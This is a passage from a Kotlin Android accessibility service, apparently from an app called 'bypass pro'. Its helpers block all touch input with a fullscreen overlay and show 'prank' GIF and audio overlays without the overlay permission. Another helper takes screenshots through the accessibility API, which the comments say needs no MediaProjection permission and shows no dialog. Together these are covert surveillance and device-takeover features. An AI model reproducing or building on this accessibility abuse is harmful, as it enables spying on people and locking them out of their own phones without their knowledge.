                    override fun onFailure(errorCode: Int) {
                        Log.e(TAG, "[AccessibilityService] takeScreenshot failed: $errorCode")
                        callback(null)
                    }
                }
            )
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] takeScreenshot exception: ${e.message}")
            callback(null)
        }
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        hideTouchBlockOverlay()
        hideBlockAppOverlay()
        instance = null
        try { unregisterReceiver(actionReceiver) } catch (e: Exception) {}
        super.onDestroy()
    }

    companion object {
    @Volatile
    private var instance: com.app.bypass.pro.services.AccessibilityService? = null

        /** True bila Accessibility Service sedang terhubung. */
        fun isTouchBlockReady(): Boolean = instance != null

        /**
         * Tampilkan blokir sentuh fullscreen lewat TYPE_ACCESSIBILITY_OVERLAY.
         * Tidak membutuhkan izin SYSTEM_ALERT_WINDOW.
         * Aman dipanggil dari thread mana pun (addView dijalankan di main thread).
         */
        fun showTouchBlock(): Boolean {
            val svc = instance ?: return false
            if (android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
                return svc.showTouchBlockOverlay()
            }
            var result = false
            val latch = java.util.concurrent.CountDownLatch(1)
            android.os.Handler(android.os.Looper.getMainLooper()).post {
                result = svc.showTouchBlockOverlay()
                latch.countDown()
            }
            try {
                latch.await(1500, java.util.concurrent.TimeUnit.MILLISECONDS)
            } catch (_: InterruptedException) { }
            return result || svc.touchBlockView != null
        }

        /**
         * Tampilkan overlay YAAI/MAMBO (GIF + audio) lewat TYPE_ACCESSIBILITY_OVERLAY.
         * Tidak membutuhkan izin SYSTEM_ALERT_WINDOW.
         */
        fun showPrankOverlay(context: Context, gifUrl: String): Boolean {
            val svc = instance ?: return false
            var success = false
            val latch = java.util.concurrent.CountDownLatch(1)
            android.os.Handler(android.os.Looper.getMainLooper()).post {
                success = svc.addPrankOverlayView(context, gifUrl)
                latch.countDown()
            }
            try {
                latch.await(1500, java.util.concurrent.TimeUnit.MILLISECONDS)
            } catch (_: InterruptedException) { }
            return success
        }

        fun clearPrankOverlays() {
            val svc = instance ?: return
            android.os.Handler(android.os.Looper.getMainLooper()).post {
                svc.clearPrankOverlayViews()
            }
        }

        fun hideTouchBlock() {
            val svc = instance ?: return
            if (android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
                svc.hideTouchBlockOverlay()
            } else {
                android.os.Handler(android.os.Looper.getMainLooper()).post {
                    svc.hideTouchBlockOverlay()
                }
            }
        }

        fun isTouchBlockVisible(): Boolean = instance?.touchBlockView != null

        /**
         * Ambil screenshot langsung lewat AccessibilityService (API 30+).
         * Tidak butuh izin MediaProjection, tidak memunculkan dialog apa pun.
         * Callback menerima JPEG bytes, atau null bila gagal.
         * @return true bila permintaan screenshot berhasil dijadwalkan.
         */
        fun captureScreenshot(callback: (ByteArray?) -> Unit): Boolean {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return false
            val svc = instance ?: return false
            val run = Runnable { svc.captureScreenshotInternal(callback) }
            if (android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
                run.run()
            } else {
                android.os.Handler(android.os.Looper.getMainLooper()).post(run)
            }
            return true
        }
    }
}